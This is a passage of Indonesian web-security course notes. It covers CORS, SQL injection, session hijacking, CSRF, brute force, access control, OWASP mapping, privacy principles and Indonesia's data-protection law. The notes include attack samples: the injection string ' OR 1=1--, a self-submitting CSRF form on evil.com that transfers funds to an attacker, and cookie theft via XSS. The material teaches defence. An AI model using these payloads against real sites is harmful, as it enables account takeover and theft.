| `Strict-Transport-Security` | `max-age=31536000; includeSubDomains` | Downgrade ke HTTP dan penyadapan cookie |
| `X-Content-Type-Options` | `nosniff` | File dijalankan sebagai tipe yang salah |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Bocornya URL lengkap ke situs lain |
| `Permissions-Policy` | `camera=(), geolocation=()` | Penyalahgunaan fitur browser yang tidak dipakai |
| CSP `frame-ancestors` | `'none'` | Clickjacking |

Nilai `max-age=31536000` pada HSTS sama dengan 365 hari, sehingga browser mengingat selama setahun bahwa situs hanya boleh diakses melalui HTTPS. Header situs sendiri dapat diperiksa dengan MDN HTTP Observatory atau securityheaders.com.

### Langkah pengerjaan

Input soal: pernyataan pilihan ganda tentang CORS.

1. Periksa **siapa yang menegakkan**: jawaban yang benar adalah browser; server hanya mengirim header izin.
2. Periksa **apa yang dilindungi**: CORS melonggarkan SOP secara terkendali untuk pembacaan respons; ia tidak mencegah request terkirim dan tidak melindungi server.
3. Periksa **kaitan dengan serangan**: CORS tidak mencegah CSRF; salah konfigurasi CORS (Origin dipantulkan bersama credentials) justru membocorkan data dan termasuk A02.
4. Periksa **preflight**: terjadi untuk `PUT`/`PATCH`/`DELETE`, JSON, atau header khusus, dengan method `OPTIONS`.

Bentuk jawaban akhir: setiap pernyataan dinyatakan benar atau salah dengan satu kalimat alasan dari keempat pemeriksaan di atas.

## SQL Injection

Setelah serangan di sisi browser, pembahasan beralih ke server. SQL injection menyasar perangkat lunak yang memakai database SQL, dan berhasil ketika input pengguna ditempelkan ke perintah SQL sebagai teks. Penyerang mengetik potongan SQL ke kolom form, misalnya `' OR 1=1--`, lalu database menjalankan query yang sudah termodifikasi dan mengembalikan data yang seharusnya tidak pernah dilihat penyerang. SQL injection adalah kerabat XSS di sisi server dan termasuk A05 Injection.

Slide menggambarkan alurnya dalam lima langkah. Aplikasi menampilkan form kepada penyerang. Penyerang mengirim serangan di dalam data form. Aplikasi meneruskan serangan itu ke database di dalam query SQL. Database menjalankan query yang memuat serangan dan mengirim hasil terenkripsi kembali ke aplikasi. Terakhir, aplikasi mendekripsi data seperti biasa dan mengirim hasilnya ke pengguna. Langkah keempat dan kelima menunjukkan bahwa enkripsi database tidak menolong, karena aplikasi sendiri yang mendekripsi data untuk penyerang. Begitu pula firewall tidak menolong, karena serangan berjalan di dalam request HTTP biasa.

![SQL injection pada query hasil konkatenasi dibandingkan prepared statement](diagrams/keamanan-privasi-sqli.svg)

Diagram tersebut menelusuri input yang sama melalui dua jalur. Pada jalur rentan, input ditempelkan ke string query sehingga petik penutup milik penyerang mengakhiri literal, `OR 1=1` membuat kondisi selalu benar, dan `--` mengubah sisa query menjadi komentar. Pada jalur aman, template query dan data dikirim terpisah, sehingga database mencari akun yang nomornya persis string `' OR 1=1--` dan tidak menemukan apa pun.

### Memperbaiki SQL injection

Kode rentan pada slide menempelkan parameter langsung ke query.

```php
$sql = "SELECT * FROM accounts WHERE acct = '" . $_GET['acct'] . "'";
$rows = $db->query($sql);
```

Perbaikannya adalah parameterized query (prepared statement), yaitu query dengan placeholder yang nilainya dikirim terpisah.

```php
$stmt = $db->prepare("SELECT * FROM accounts WHERE acct = ?");
$stmt->execute([$_GET['acct']]);
```

```js
// Node.js (pg)
db.query('SELECT * FROM accounts WHERE acct = $1', [req.query.acct]);
```

Query dan data berjalan terpisah, sehingga input tidak pernah dapat menjadi SQL. Slide menambahkan tiga catatan:

- **Allowlist identifier.** Nama tabel dan kolom tidak dapat dijadikan parameter, sehingga pilih dari daftar tetap, misalnya kolom pengurutan hanya boleh `nama` atau `tanggal`.
- **Least privilege.** Akun database milik aplikasi hanya mendapat hak yang diperlukan, tanpa `DROP` dan tanpa hak admin, sehingga dampak injection yang lolos tetap terbatas.
- **ORM membantu, tetapi ada pengecualian.** Helper raw query seperti `whereRaw` atau `$queryRawUnsafe` membawa kembali risiko yang sama.

> [!warning] Miskonsepsi umum
> Mengganti tanda petik secara manual atau "tidak memakai SQL" sering dianggap solusi injection. Escaping manual mudah terlewat dan berbeda untuk tiap konteks, sedangkan berpindah ke database NoSQL tidak menghapus injection karena query NoSQL juga dapat disuntik. Solusi yang benar adalah memisahkan kode dari data dengan prepared statement atau bind variable.

### Langkah pengerjaan

Input soal: daftar opsi "cara mencegah injection".

1. Nyatakan benar setiap opsi yang **memisahkan data dari kode**: menghindari string concatenation, memakai bind variable, memakai prepared statement.
2. Nyatakan benar opsi **encoding atau escaping input sebelum masuk interpreter**, dengan catatan bahwa cara ini adalah pertahanan pelengkap yang harus sesuai konteks interpreter.
3. Nyatakan salah opsi yang **menghindari teknologi** tanpa menutup akar masalah, misalnya "tidak memakai SQL", karena interpreter lain tetap dapat disuntik.
4. Bila ada opsi least privilege atau allowlist identifier, nyatakan benar sebagai pembatas dampak.

Bentuk jawaban akhir: setiap opsi benar atau salah dengan alasan "memisahkan data dari kode" atau "tidak menyentuh akar masalah".

## Session Hijacking dan CSRF

Setelah login, session cookie menggantikan password, sehingga siapa pun yang memegang cookie dianggap sebagai pemiliknya sampai sesi berakhir. **Session hijacking** adalah pengambilalihan sesi dengan cara mendapatkan session ID korban. Slide menyebut tiga cara penyerang memperolehnya:

- **XSS**: script yang disuntikkan mengirim `document.cookie` ke penyerang.
- **Sniffing**: cookie dikirim melalui HTTP biasa tanpa enkripsi, sehingga dapat disadap di jaringan yang sama.
- **Session fixation**: penyerang menanam session ID yang sudah ia ketahui sebelum korban login, lalu memakainya setelah korban login.

### Memperbaiki session hijacking

Perbaikan dilakukan di dua tempat. Di sisi cookie, server memasang atribut berikut.

```http
Set-Cookie: sid=9f2c41…; HttpOnly; Secure; SameSite=Lax; Path=/
```

| Atribut | Efek | Serangan yang ditutup |
| --- | --- | --- |
| `HttpOnly` | JavaScript tidak dapat membaca cookie | XSS tidak dapat mencurinya |
| `Secure` | Cookie hanya dikirim melalui HTTPS | Cookie tidak dapat disadap |
| `SameSite=Lax` | Cookie tidak dikirim pada POST lintas situs | Sebagian besar CSRF terblokir |

Di sisi server, slide menganjurkan tiga tindakan. Pertama, gunakan HTTPS di semua halaman ditambah HSTS, sehingga browser tidak pernah memakai HTTP biasa untuk situs Anda. Kedua, buat session ID baru setelah login dan setelah perubahan hak akses, sehingga session fixation gagal karena ID yang ditanam penyerang tidak lagi berlaku. Ketiga, gunakan sesi pendek dengan idle timeout dalam hitungan menit, bukan hari, dan pastikan logout menghapus sesi di server.

### Cross-Site Request Forgery

Cross-Site Request Forgery (CSRF) memanfaatkan dua sifat yang sudah dibahas: SOP mengizinkan pengiriman form lintas situs, dan browser menambahkan cookie dengan sendirinya. Akibatnya, situs lain dapat memalsukan request atas nama korban yang sedang login. CSRF termasuk A06 Insecure Design dalam OWASP, karena juga memanfaatkan tidak adanya pemeriksaan pada request yang mengubah state.

Halaman di `evil.com` pada slide berisi form tersembunyi yang langsung terkirim saat halaman dibuka.

```html
<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="1000000">
</form>
<script>document.forms[0].submit();</script>
```

![Alur serangan CSRF beserta pertahanan yang memutus langkah keempat](diagrams/keamanan-privasi-csrf.svg)

Diagram tersebut menunjukkan bahwa serangan baru berhasil pada langkah keempat, ketika request palsu tiba di bank.com membawa cookie korban. Semua pertahanan bekerja di titik itu: `SameSite` membuat cookie tidak ikut, token dan pemeriksaan Origin membuat server menolak request, dan re-autentikasi membuat aksi sensitif tidak dapat diselesaikan tanpa password korban.

### Memperbaiki CSRF

Slide memberi lima perbaikan:

1. **SameSite cookie.** Atur `SameSite=Lax` atau `Strict` secara eksplisit, jangan mengandalkan default browser.
2. **Anti-CSRF token.** Token acak per sesi dikirim dalam hidden field dan diperiksa pada setiap request yang mengubah state. Server membandingkannya dengan token yang tersimpan di sesi, dan bila token hilang atau berbeda, server menjawab `403`.
3. **Periksa header Origin.** Tolak `POST`, `PUT`, dan `DELETE` yang `Origin`-nya bukan situs Anda.
4. **Tidak ada perubahan state pada GET.** GET hanya membaca; perubahan memakai `POST`, `PUT`, atau `DELETE`.
5. **Re-autentikasi untuk aksi sensitif**, seperti mengganti password atau email dan mentransfer uang.

```html
<form method="POST" action="/transfer">
  <input type="hidden" name="csrf_token" value="b7e1c9…">
  …
</form>
```

> [!warning] Miskonsepsi umum
> CSRF sering dianggap dicegah oleh CORS atau oleh HTTPS. Request palsu tetap terkirim dari browser korban beserta cookie-nya, baik melalui HTTP maupun HTTPS, dan CORS hanya mencegah evil.com membaca respons. Yang mencegah CSRF adalah SameSite cookie, anti-CSRF token, dan pemeriksaan Origin.

## Brute Force dan Denial of Service

Serangan berikutnya tidak memanfaatkan bug pada kode, melainkan memanfaatkan volume. Pada **brute force attack**, penyerang mengetahui username yang valid lalu menebak password berulang-ulang. Alat yang dipakai memang membangkitkan kombinasi, tetapi biasanya dimulai dari daftar password paling umum dan password yang pernah bocor. Variannya adalah **credential stuffing**, yaitu mencoba pasangan username dan password yang bocor dari situs lain. Serangan ini berhasil karena banyak pengguna memilih password lemah atau memakai ulang password yang sama.

**Denial of service** (DoS) bertujuan membuat sistem tidak dapat dipakai oleh pengguna sah, sehingga menyerang availability. Bentuknya antara lain DDoS, yaitu botnet yang membanjiri aplikasi dengan request; serangan tingkat aplikasi, ketika endpoint mahal seperti pencarian, laporan, atau login kelebihan beban lebih dulu; dan user lockout, yaitu sengaja gagal login berulang kali agar akun pengguna asli terkunci. Bentuk terakhir memperlihatkan trade-off yang sulit: bila akun dikunci setelah beberapa kali gagal, penyerang dapat melakukan lockout attack; bila akun tidak pernah dikunci, brute force menjadi mudah. Karena keputusan ini adalah keputusan desain, slide mengaitkannya dengan A06 Insecure Design.

### Memperbaiki brute force dan DoS

| Melindungi login | Melindungi ketersediaan |
| --- | --- |
| Rate limit per IP dan per akun, misalnya 5 percobaan per menit | CDN atau WAF menyerap DDoS volumetrik |
| Progressive delay atau CAPTCHA sebagai ganti hard lockout | Rate limit dan cache untuk endpoint mahal (pencarian, laporan) |
| Multi-factor authentication | Timeout dan batas ukuran request |
| Tolak password yang ada di daftar kebocoran | Autoscaling serta alert saat lonjakan trafik |
| Passphrase panjang lebih baik daripada aturan kompleksitas | |

Progressive delay menyelesaikan trade-off lockout: setiap kegagalan menambah waktu tunggu, sehingga brute force menjadi sangat lambat, tetapi pengguna asli tidak terkunci permanen.

> [!example] Contoh
> Dibuat penulis untuk menunjukkan pengaruh rate limit, dengan asumsi PIN 6 digit dan penyerang mampu mencoba 1000 kali per detik bila tidak dibatasi. Ruang tebakannya $10^6 = 1\,000\,000$ kombinasi. Tanpa rate limit, semua kombinasi habis dalam $10^6 / 1000 = 1000$ detik, atau sekitar 16,7 menit. Dengan rate limit 5 percobaan per menit per akun, waktunya menjadi $10^6 / 5 = 200\,000$ menit, atau sekitar 138,9 hari. Bila rate limit hanya dipasang per IP dan penyerang memakai botnet 1000 IP, laju tebakan naik menjadi $1000 \cdot 5 = 5000$ per menit, sehingga semua kombinasi habis dalam 200 menit (sekitar 3,3 jam). Tafsirnya, rate limit per akun wajib ada di samping rate limit per IP.

## Security Control

Bagian sebelumnya membahas serangan satu per satu; bagian ini menyusun perlindungannya menjadi lapisan, sesuai prinsip defense in depth. Slide menyebut lima cara sebuah control menghadapi serangan:

- **Prevent**: mencegah dengan memblokir serangan atau menutup vulnerability, misalnya prepared statement.
- **Deter**: mempersulit serangan walaupun tidak mustahil, misalnya rate limit.
- **Deflect**: membuat sasaran lain lebih menarik atau sasaran ini kurang menarik, misalnya menyembunyikan halaman admin dari URL yang mudah ditebak.
- **Detect**: mengenali serangan saat terjadi atau sesudahnya, misalnya alert dari log.
- **Recover**: memulihkan dampak serangan, misalnya restore dari backup dan mencabut sesi.

### Authentication

Authentication adalah pembuktian bahwa pengguna memang orang yang ia akui, dan dibutuhkan setiap kali aplikasi menyimpan data pengguna. Slide menganjurkan multi-factor authentication (MFA), yaitu gabungan sesuatu yang diketahui (password) dengan sesuatu yang dimiliki (ponsel, kunci keamanan) atau sesuatu yang melekat pada diri (sidik jari). Password disimpan dengan hash yang lambat dan diberi salt, yaitu Argon2id atau bcrypt, dan tidak pernah sebagai teks biasa, MD5, atau SHA-1. Hash yang lambat membuat penyerang yang mencuri database tetap membutuhkan waktu sangat lama untuk menebak setiap password, sedangkan salt membuat dua password yang sama menghasilkan hash berbeda.

### Authorization

Authentication menjawab "siapa Anda", sedangkan authorization menjawab "apa yang boleh Anda lakukan". Access control policy menetapkan siapa yang boleh mengakses data apa dan dengan cara apa. Pemeriksaan izin harus dilakukan di server, pada setiap request, dengan prinsip deny by default. Bila pemeriksaan ini rusak, terjadi **IDOR** (Insecure Direct Object Reference): mengganti `/invoice/123` menjadi `/invoice/124` menampilkan invoice milik pengguna lain. Itulah sebabnya A01 Broken Access Control menjadi risiko nomor satu dalam OWASP Top 10:2025.

Dalam framework web, pemeriksaan autentikasi dan otorisasi biasanya dipasang sebagai **middleware**, yaitu fungsi yang berjalan sebelum handler route dan dapat menghentikan request. Pola umumnya di Express adalah sebagai berikut.

```js
function requireLogin(req, res, next) {
  if (!req.session.userId) {
    return res.status(401).json({ error: 'login required' });
  }
  next();
}

router.get('/posts/:id', postController.show);                  // publik
router.delete('/posts/:id', requireLogin, postController.remove); // perlu login
```

Middleware `requireLogin` hanya menjawab pertanyaan autentikasi. Handler `remove` tetap harus memeriksa otorisasi, yaitu apakah post tersebut milik pengguna yang login; tanpa pemeriksaan itu, aplikasi tetap rentan IDOR.

### Access control list dan role

Access control list (ACL) menghubungkan pengguna dengan resource dan aksi yang boleh mereka lakukan. Contohnya, reviewer boleh membaca dan mengomentari file buku, tetapi tidak boleh mengedit atau menghapusnya. ACL per pengguna cepat membesar, sehingga izin sebaiknya diberikan kepada kelompok. Pendekatan yang umum adalah role-based access control (RBAC): pengguna mendapat role (misalnya admin, editor, viewer), dan role mendapat izin.

### Encryption

Encryption membuat data tidak terbaca tanpa kunci, dan decryption membalikkannya. Encryption simetris memakai satu kunci bersama, sedangkan encryption asimetris memakai pasangan kunci publik dan privat. Data dilindungi di dua keadaan: saat transit dengan TLS (HTTPS), dan saat tersimpan (at rest) dengan disk, kolom database, dan backup yang terenkripsi. Hashing bukan encryption, karena hashing satu arah dan tidak dapat dibalik; sifat itulah yang membuat hashing dipakai untuk password. Kegagalan di area ini termasuk A04 Cryptographic Failures.

### Logging dan monitoring

Logging memungkinkan control jenis detect dan memenuhi accountability. Slide membedakan apa yang perlu dan yang tidak boleh dicatat.

| Catat | Jangan pernah dicatat |
| --- | --- |
| Login gagal dan berhasil, serta lockout | Password, termasuk password yang salah |
| Penolakan akses (403) | Session ID, token, API key |
| Laporan pelanggaran CSP | Nomor kartu atau nomor identitas lengkap |
| Kegagalan validasi input | Data pribadi yang tidak diperlukan |
| Perubahan admin dan hak akses | |

Log hanya berguna bila ada yang membacanya, sehingga pasang alert pada lonjakan, misalnya 100 login gagal per menit dari satu IP. Kegagalan di area ini termasuk A09 Security Logging and Alerting Failures.

### Software supply chain

Setiap package yang dipakai adalah kode yang Anda percayai dan harus Anda rawat. Slide memberi empat langkah. Pertama, kunci versi dengan meng-commit `package-lock.json` atau `composer.lock`, sehingga setiap build memasang kode yang sama. Kedua, pindai secara rutin dengan `npm audit`, `composer audit`, atau Dependabot untuk menandai package yang memiliki kerentanan. Ketiga, hapus package yang tidak dipakai. Keempat, verifikasi script dari CDN dengan Subresource Integrity (SRI), sehingga browser menolak file bila hash-nya berubah.

```html
<script src="https://cdn.example.com/lib.js"
        integrity="sha384-…"
        crossorigin="anonymous"></script>
```

Langkah pertama sampai ketiga menangani A03 Software Supply Chain Failures, sedangkan SRI menangani A08 Software or Data Integrity Failures.

### Prinsip desain software security

Soal pilihan ganda lama menanyakan prinsip desain software security. Prinsip ini berasal dari buku referensi kuliah (Foundations of Security) dan tercermin di beberapa slide:

- **Least privilege**: setiap komponen hanya mendapat hak minimum yang dibutuhkan, seperti akun database tanpa `DROP`.
- **Defense in depth**: beberapa lapis perlindungan, sehingga satu lapis yang gagal ditangkap lapis berikutnya, seperti output encoding ditambah CSP.
- **Fail-safe** (fail-safe defaults): ketika terjadi kesalahan atau tidak ada aturan yang cocok, sistem menolak akses, seperti deny by default.
- **Secure by default**: konfigurasi bawaan sudah aman tanpa perlu diatur pengguna, seperti framework yang melakukan escaping secara default.

### Langkah pengerjaan

#### Risiko route yang tidak dibatasi autentikasi

Input soal: daftar fitur aplikasi beserta route-nya, dan route mana yang tidak dilindungi.

1. Kelompokkan route menjadi route baca publik (misalnya cek ketersediaan) dan route pengubah state (misalnya memesan, membatalkan, mengedit, menghapus).
2. Untuk route pengubah state tanpa autentikasi, uraikan risikonya: siapa pun dapat memanggil route itu langsung dengan `curl`; tidak ada identitas pelaku sehingga accountability hilang; penyerang dapat membatalkan atau mengubah data milik orang lain (IDOR, A01); bot dapat memborong slot sehingga pengguna sah tidak kebagian (DoS logis, availability); data pribadi pemesan dapat terbaca bila respons memuatnya (confidentiality).
3. Tambahkan risiko turunan: tanpa sesi, CSRF token tidak dapat diikat ke pengguna, dan audit log tidak dapat menunjuk pelaku.
4. Tutup dengan solusi: middleware autentikasi pada route pengubah state, pemeriksaan kepemilikan pada handler, rate limit, dan logging.
5. Bila soal meminta konfigurasi route, tulis route publik tanpa middleware dan route pengubah state dengan middleware autentikasi.

Bentuk jawaban akhir: daftar risiko yang masing-masing menyebut sifat CIA atau risiko OWASP-nya, diikuti potongan konfigurasi route dengan middleware.

#### Pilihan ganda prinsip software security design

Input soal: daftar nama prinsip, sering dengan ejaan yang menjebak.

1. Cocokkan setiap opsi dengan empat prinsip: least privilege, defense in depth, fail-safe, secure by default.
2. Perhatikan salah ketik pada soal: "File-safe" dimaksudkan sebagai fail-safe, dan "Less privilege" dimaksudkan sebagai least privilege. Nyatakan asumsi ini dalam jawaban.
3. Opsi yang merupakan alat jaringan (firewall, DMZ) bukan prinsip desain software.

Bentuk jawaban akhir: setiap opsi benar atau salah beserta prinsip yang dimaksud.

## Privasi dan Perlindungan Data

Keamanan melindungi data dari pihak yang tidak berhak, tetapi privasi mengajukan pertanyaan yang berbeda: apakah pihak yang berhak memegang data pun memperlakukannya secara layak. Privacy adalah urusan pengumpulan, pembagian, dan penggunaan yang layak atas informasi pribadi yang dipegang oleh pihak lain, seperti perusahaan, rumah sakit, atau aplikasi. Apa yang dianggap pribadi berubah dari waktu ke waktu dan berbeda antarorang. Budaya dan usia ikut membentuknya: misalnya penghasilan dianggap pribadi di sebagian negara, sedangkan negara lain memublikasikan data pajak. Sebagai pengembang, kitalah yang memutuskan data apa yang dikumpulkan dan bagaimana data itu dilindungi.

### Security dibandingkan privacy

Kedua konsep sering dipertukarkan, padahal keduanya menjawab pertanyaan yang berbeda dan dapat gagal secara terpisah.

| Aspek | Security | Privacy |
| --- | --- | --- |
| Pertanyaan inti | Apakah data dan sistem terlindung dari pihak tak berhak? | Apakah data pribadi dikumpulkan, dipakai, dan dibagikan secara layak? |
| Objek | Semua aset: data, layanan, server, kode | Data pribadi milik individu (data subject) |
| Ancaman utama | Penyerang dari luar atau orang dalam yang menyalahgunakan akses | Juga pemegang data yang sah, yaitu aplikasi itu sendiri |
| Ukuran | CIA, authentication, accountability | Awareness, purpose, consent, data lifetime, hak data subject |
| Alat | Encryption, access control, CSP, rate limit | Minimisasi data, persetujuan, kebijakan retensi, anonimisasi |
| Acuan | OWASP Top 10, standar keamanan | UU PDP, GDPR, prinsip perlindungan data |
| Hubungan | Syarat perlu bagi privacy | Tidak cukup dijamin oleh security saja |

Baris terakhir tabel merangkum hubungannya. Tanpa security, privasi pasti gagal karena data dapat dicuri. Sebaliknya, sistem yang sangat aman tetap dapat melanggar privasi, misalnya bila aplikasi menjual riwayat lokasi pengguna kepada pengiklan tanpa persetujuan.

> [!warning] Miskonsepsi umum
> Privacy sering dianggap bagian kecil dari security, sehingga cukup diatasi dengan enkripsi. Enkripsi hanya mencegah pihak luar membaca data. Pengumpulan data berlebih, pemakaian di luar tujuan, atau berbagi data tanpa persetujuan tetap melanggar privasi walaupun semua datanya terenkripsi.

### Prinsip perlindungan data

Slide merinci tujuh prinsip perlindungan data yang menjadi kewajiban pengembang:

1. **Awareness and control**: pengguna diberi tahu data apa yang dikumpulkan saat memakai produk, dan memiliki kendali atas data pribadi yang dikumpulkan darinya.
2. **Purpose**: pengguna diberi tahu alasan pengumpulan data, dan data tidak boleh dipakai untuk tujuan lain.
3. **Consent**: aplikasi harus selalu mendapat persetujuan pengguna sebelum membuka datanya kepada orang lain.
4. **Data lifetime**: data tidak disimpan lebih lama dari yang diperlukan; bila pengguna menghapus akunnya, data pribadi yang terkait harus dihapus.
5. **Secure storage**: data disimpan dengan aman sehingga tidak dapat diubah atau dibuka oleh pihak tak berhak.
6. **Discovery and error correction**: pengguna dapat mengetahui data pribadi apa yang disimpan, dan dapat memperbaiki kesalahannya.
7. **Location**: data tidak disimpan di negara dengan hukum perlindungan data yang lebih lemah, kecuali ada perjanjian eksplisit bahwa aturan yang lebih kuat tetap ditegakkan.

Prinsip kelima adalah titik temu dengan security, sedangkan enam prinsip lainnya murni urusan privasi.

### Praktik umum yang mengancam privasi

Soal ujian sering meminta praktik aplikasi web yang mengancam privasi beserta cara kerjanya. Daftar berikut disusun dari pelanggaran terhadap prinsip di atas, sehingga setiap praktik dapat dikaitkan langsung dengan prinsip yang dilanggar dan perbaikannya.

| Praktik | Cara kerja | Prinsip yang dilanggar | Cara mengatasi |
| --- | --- | --- | --- |
| Third-party tracking cookie dan pixel | Script iklan atau analytics pihak ketiga memasang cookie yang sama di banyak situs, sehingga riwayat kunjungan pengguna lintas situs dapat dirangkai menjadi profil | Awareness, consent | Banner persetujuan dengan opsi menolak, nonaktifkan tracker sampai pengguna setuju, `Referrer-Policy` ketat |
| Pengumpulan data berlebih | Form atau izin aplikasi meminta data yang tidak diperlukan fitur, misalnya NIK, lokasi, atau kontak | Purpose, data minimisation | Kumpulkan hanya data yang dibutuhkan, `Permissions-Policy` untuk fitur yang tidak dipakai |
| Berbagi atau menjual data ke pihak ketiga | Data pengguna dikirim ke mitra iklan atau dijual tanpa izin | Consent, purpose | Minta persetujuan eksplisit per tujuan, perjanjian pemrosesan data |
| Browser fingerprinting | Kombinasi atribut browser (user agent, font, resolusi, canvas) dipakai untuk mengenali pengguna tanpa cookie, sehingga penghapusan cookie tidak menolong | Awareness, control | Hindari fingerprinting, ungkapkan pelacakan di kebijakan privasi |
| Retensi tanpa batas | Data akun yang dihapus tetap tersimpan di database, log, atau backup | Data lifetime | Kebijakan retensi, penghapusan berantai saat akun dihapus |
| Data pribadi di URL atau log | Email atau token ditaruh di query string sehingga tercatat di log server dan bocor lewat header Referer | Secure storage | Kirim data sensitif di body POST, jangan mencatat data pribadi |
| Dark pattern pada persetujuan | Tombol "setuju" dibuat mencolok, opsi menolak disembunyikan, atau kotak persetujuan sudah tercentang | Consent | Persetujuan aktif, opsi menolak sama mudahnya dengan setuju |

### UU PDP di Indonesia

Di Indonesia, perlindungan data pribadi diatur oleh UU PDP, yaitu Undang-Undang Nomor 27 Tahun 2022 tentang Pelindungan Data Pribadi. Undang-undang ini disahkan pada 17 Oktober 2022, masa transisi dua tahunnya berakhir pada Oktober 2024, dan isinya banyak mengacu pada GDPR Uni Eropa. Hak data subject menurut UU PDP antara lain hak atas informasi pemrosesan, hak akses dan salinan data, hak koreksi, hak penghapusan, hak menarik persetujuan, dan hak membatasi pemrosesan. Bila terjadi kebocoran data, pengendali data wajib memberi tahu secara tertulis kepada data subject dan lembaga paling lambat $3 \cdot 24$ jam, yaitu 72 jam (Pasal 46).

Bagi pengembang, slide meringkas kewajiban ini menjadi tiga kebiasaan: kumpulkan data sesedikit mungkin, enkripsi data dan catat setiap aksesnya, serta siapkan rencana penanganan kebocoran sebelum kebocoran terjadi. Ringkasan ini adalah panduan teknis untuk pengembang, bukan nasihat hukum.

### Daftar hardening aplikasi web

Slide menutup kuliah dengan daftar pengamanan yang masing-masing dipetakan ke risiko OWASP. Daftar ini menjadi bank jawaban untuk bagian "solusi" pada soal esai.

| Pengamanan | Risiko | Pengamanan | Risiko |
| --- | --- | --- | --- |
| Parameterized query | A05 | Rate limiting dan MFA | A07 |
| Output encoding dan strict CSP | A05 | Otorisasi di server, deny by default | A01 |
| Security header dan CORS sempit | A02 | Argon2id atau bcrypt untuk password | A04 |
| HTTPS di semua halaman dan HSTS | A04 | Dependency scanning dan SRI | A03, A08 |
| Cookie `HttpOnly`, `Secure`, `SameSite` | A07 | Logging dan alert | A09 |
| CSRF token pada perubahan state | A06 | Kumpulkan hanya data yang diperlukan | UU PDP |

### Langkah pengerjaan

#### Aspek pembeda privacy dan security

Input soal: permintaan menjelaskan perbedaan paling mendasar.

1. Tulis definisi satu kalimat untuk masing-masing: security melindungi data dan sistem dari pihak tak berhak (CIA); privacy mengatur pengumpulan, penggunaan, dan pembagian data pribadi secara layak oleh pihak yang memegangnya.
2. Sebut aspek pembeda utama: **siapa ancamannya** (penyerang untuk security; pemegang data yang sah pun dapat melanggar privacy).
3. Tambahkan dua aspek pendukung dari tabel: objek yang dilindungi dan alat atau acuannya.
4. Tutup dengan hubungan: security adalah syarat perlu, tetapi tidak cukup untuk privacy, beserta satu contoh sistem aman yang melanggar privasi.

Bentuk jawaban akhir: dua definisi, satu aspek pembeda utama, dua aspek pendukung, satu contoh.

#### Praktik pengancam privasi, solusi, dan kerentanan OWASP

Input soal: jumlah praktik (minimal dua), jumlah solusi, dan jumlah kerentanan OWASP (minimal empat).

1. Bagian (a): pilih dua praktik dari tabel praktik pengancam privasi, utamakan third-party tracking cookie dan pengumpulan atau pembagian data tanpa persetujuan. Untuk setiap praktik, jelaskan **cara kerjanya** secara teknis, karena soal selalu bertanya "bagaimana hal tersebut berfungsi".
2. Bagian (b): untuk setiap praktik, tulis satu solusi yang sesuai prinsip perlindungan data (consent, purpose, minimisation, data lifetime) dan jelaskan cara kerjanya. Sebutkan UU PDP sebagai dasar kewajiban.
3. Bagian (c): pakai resep OWASP pada bagian Software Security dan OWASP Top 10, yaitu A01, A04, A05, A07, masing-masing dengan contoh pencurian data dan perbaikannya.
4. Pastikan bagian (a) dan (b) membahas privasi (perilaku aplikasi itu sendiri), sedangkan bagian (c) membahas security (serangan pihak luar), karena penguji menilai pemisahan ini.

Bentuk jawaban akhir: tiga blok berlabel (a), (b), (c), masing-masing berupa daftar bernomor.

## Analisis Keamanan dan Privasi pada Studi Kasus

Soal esai terbaru tidak lagi menanyakan konsep secara terpisah, melainkan memberi sebuah aplikasi, misalnya LMS dengan 1000 mahasiswa atau sistem akademik dengan 1000 pengguna harian, lalu meminta issue, vulnerability, eksploitasi, dan solusi untuk security dan privacy. Bagian ini merangkai semua bagian sebelumnya menjadi satu cara analisis yang dapat dipakai untuk aplikasi apa pun.

### Membaca studi kasus

Analisis dimulai dari tiga pertanyaan. Pertama, **aset apa yang bernilai**: untuk aplikasi akademik, asetnya adalah akun, nilai, tugas, data pribadi (NIM, NIK, alamat, nomor telepon), dan riwayat aktivitas. Kedua, **siapa aktornya**: mahasiswa, dosen, admin, dan pihak luar, dengan catatan bahwa penyerang yang paling realistis pada aplikasi kampus sering kali adalah pengguna sah yang mencoba melampaui haknya. Ketiga, **di mana titik masuknya**: halaman login, route yang memakai ID (nilai, tugas), form yang menampilkan input pengguna lain (forum, komentar), unggahan file, dan API yang dipanggil dari browser.

Perbedaan istilah dalam soal juga perlu dijaga. **Issue** adalah masalah atau risiko pada tingkat bisnis, misalnya "nilai mahasiswa dapat diubah oleh pihak tak berhak". **Vulnerability** adalah kelemahan teknis penyebabnya, misalnya "route ubah nilai tidak memeriksa role dosen". **Eksploitasi** adalah langkah penyerang memanfaatkan kelemahan itu. **Solusi** adalah control yang menutupnya.

### Bank issue dan vulnerability untuk aplikasi akademik

| Jenis | Issue (tingkat bisnis) | Vulnerability (teknis) | Eksploitasi | Solusi |
| --- | --- | --- | --- | --- |
| Security | Pengambilalihan akun mahasiswa atau dosen | Login tanpa rate limit dan tanpa MFA; password disimpan dengan hash cepat | Credential stuffing dengan password bocor dari situs lain | Rate limit per akun dan IP, MFA, Argon2id atau bcrypt, tolak password bocor |
| Security | Nilai atau tugas diubah oleh pihak tak berhak | IDOR atau otorisasi hanya di frontend | Mengganti ID pada `PUT /nilai/{id}` atau memanggil API langsung | Otorisasi di server, deny by default, RBAC, log perubahan |
| Security | Pencurian sesi melalui forum diskusi | Stored XSS karena komentar ditampilkan tanpa encoding | Komentar berisi script mengirim `document.cookie` ke penyerang | Output encoding, strict CSP, cookie `HttpOnly` |
| Security | Kebocoran database | SQL injection pada fitur pencarian | Input `' OR 1=1--` pada kolom pencarian | Prepared statement, least privilege akun database |
| Security | Layanan tidak dapat dipakai saat pengumpulan tugas | Endpoint unggah dan pencarian tanpa batas | Banjir request atau file berukuran besar | Rate limit, batas ukuran request, CDN atau WAF, autoscaling |
| Privacy | Data pribadi mahasiswa terbuka ke pengguna lain | Respons API memuat field berlebih (NIK, alamat, telepon) | Membuka DevTools dan membaca respons JSON daftar peserta | Kirim hanya field yang diperlukan, minimisasi data |
| Privacy | Pelacakan aktivitas belajar tanpa sepengetahuan mahasiswa | Script analytics pihak ketiga tanpa persetujuan | Pihak ketiga merangkai profil dari cookie lintas situs | Banner persetujuan, analytics self-hosted, kebijakan privasi |
| Privacy | Data disimpan lebih lama dari perlu | Tidak ada kebijakan retensi; akun alumni tidak pernah dihapus | Kebocoran lama tetap memuat data alumni | Kebijakan retensi, penghapusan dan anonimisasi berkala |
